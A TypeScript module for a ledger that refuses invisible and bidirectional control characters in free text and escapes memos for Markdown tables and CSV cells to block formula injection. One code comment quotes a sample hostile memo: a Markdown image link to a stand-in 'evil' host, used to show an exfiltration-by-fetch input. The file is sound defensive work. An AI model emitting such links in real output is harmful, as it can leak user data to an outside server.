/**
 * Free text (memos, account names, payees, invoice numbers) can come from outside the trust
 * boundary: an invoice PDF, an email, a model. The ledger refuses text that could hide or
 * reorder what a reader sees, and the renderers escape what they print.
 */

// Code point ranges refused in free text: C0/C1 controls (newline and tab included), DEL, zero-width
// characters and marks, bidi embedding/override/isolate controls, line and paragraph separators
// and the BOM. The class is built from numbers so no invisible character sits in this source.
const UNSAFE_RANGES: ReadonlyArray<readonly [number, number]> = [
  [0x0000, 0x001f],
  [0x007f, 0x009f],
  [0x200b, 0x200f],
  [0x2028, 0x202e],
  [0x2060, 0x2069],
  [0xfeff, 0xfeff],
];
const unsafeClass = UNSAFE_RANGES.map(([lo, hi]) => {
  const hex = (n: number): string => `\\u${n.toString(16).padStart(4, "0")}`;
  return `${hex(lo)}-${hex(hi)}`;
}).join("");
const UNSAFE = new RegExp(`[${unsafeClass}]`);
const UNSAFE_G = new RegExp(`[${unsafeClass}]+`, "g");

/** True when `s` is non-empty, within `max` characters and has no control or direction marks. */
export const isSafeText = (s: unknown, max: number): s is string =>
  typeof s === "string" && s.length >= 1 && s.length <= max && !UNSAFE.test(s) && s.trim() === s;

/** Replace control and direction characters with a space and trim, so text can be posted. */
export const sanitizeText = (s: string): string => s.replace(UNSAFE_G, " ").trim();

/**
 * Escape text for a Markdown table cell. Backslash-escapes the characters that make links,
 * images, HTML, emphasis, code, headings and table breaks, so a memo such as
 * `![x](http://evil/?q=...)` renders as the literal text and cannot trigger a fetch.
 */
export function md(s: string): string {
  return s.replace(UNSAFE_G, " ").replace(/[\\`*_[\]()<>|!#~&{}]/g, (c) => `\\${c}`);
}

/**
 * A CSV cell for free text: quoted when needed, and a leading = + - @ (or tab/CR) is neutralised
 * with a single quote so a spreadsheet cannot run it as a formula.
 */
export function csvText(s: string): string {
  let t = s.replace(UNSAFE_G, " ");
  if (/^[=+\-@]/.test(t)) t = `'${t}`;
  return /[",\r\n]/.test(t) || t.startsWith(" ") || t.endsWith(" ")
    ? `"${t.replace(/"/g, '""')}"`
    : t;
}

/** A CSV cell for a value we generated ourselves (a decimal amount, an id, a date, a keyword). */
export const csvRaw = (s: string): string => (/[",\r\n]/.test(s) ? csvText(s) : s);

export const csvRow = (cells: readonly string[]): string => cells.join(",");
